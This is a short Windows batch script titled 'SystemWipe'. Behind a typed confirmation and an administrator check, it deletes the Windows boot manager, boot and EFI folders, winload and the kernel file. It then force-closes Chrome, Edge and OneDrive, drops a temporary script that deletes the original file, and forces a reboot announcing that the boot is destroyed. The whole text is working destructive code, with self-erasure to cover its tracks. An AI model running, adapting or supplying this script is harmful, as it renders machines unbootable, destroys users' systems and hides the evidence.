@echo off
title SystemWipe
color 0C
set /p c=Type ERASE-ALL to continue: 
if not "%c%"=="ERASE-ALL" exit

net session >nul 2>&1||(echo Run as admin&pause&exit)

del /f /q C:\bootmgr >nul 2>&1
rd /s /q C:\Boot\ >nul 2>&1
del /f /q C:\Windows\System32\winload.exe >nul 2>&1
del /f /q C:\Windows\System32\winload.efi >nul 2>&1
del /f /q C:\Windows\System32\ntoskrnl.exe >nul 2>&1

if exist C:\EFI\Microsoft\ (
    rd /s /q C:\EFI\Microsoft\ >nul 2>&1
)

for %%p in (chrome.exe msedge.exe onedrive.exe) do taskkill /f /im %%p >nul 2>&1

set "f=%~f0"
echo timeout /t 1 /nobreak ^>nul >"%temp%\d.bat"
echo del /f /q "%f%" ^>nul >>"%temp%\d.bat"
start /min cmd /c "%temp%\d.bat"

shutdown /r /t 5 /c "Windows boot destroyed. Reinstall required."